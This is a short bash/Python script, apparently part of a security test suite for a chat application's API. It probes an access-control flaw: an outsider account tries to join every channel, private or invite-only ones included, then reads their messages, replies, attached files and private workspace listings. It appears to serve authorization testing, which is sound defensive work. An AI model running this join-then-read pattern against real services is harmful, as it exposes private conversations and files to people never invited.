#!/usr/bin/env bash
# ATTACK: join channels we were never invited to, then read them as a member.
# RULE:   joining a private channel needs an invitation (403); joining any channel of an
#         invite_only workspace needs a redeemed workspace invitation (403).
# WHY IT MAY WORK: an app can protect every read route with "is the caller a member" and still
#         hand out membership to anyone who asks. Then all the read checks pass.
# HOW:    POST /api/channels/{id}/join on every channel id; where the answer is 2xx, read the
#         messages, pins, replies and attached files of that channel.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
joined = []
for cid in channel_ids():
    if not alive(): break
    if 200 <= post(f"/api/channels/{cid}/join", t).status < 300:
        joined.append(cid)
for cid in joined:
    if not alive(): break
    read_channel(cid, t)
for mid in sorted(KNOWN["messages"]):
    if not alive(): break
    get(f"/api/messages/{mid}/replies", t)
for fid in sorted(KNOWN["files"]):
    if not alive(): break
    get(f"/api/files/{fid}/download", t)
for s in sorted(KNOWN["slugs"]):
    get(f"/api/workspaces/{s}?include_private=1&include_archived=1", t)
    get(f"/api/workspaces/{s}/groups", t)
PY
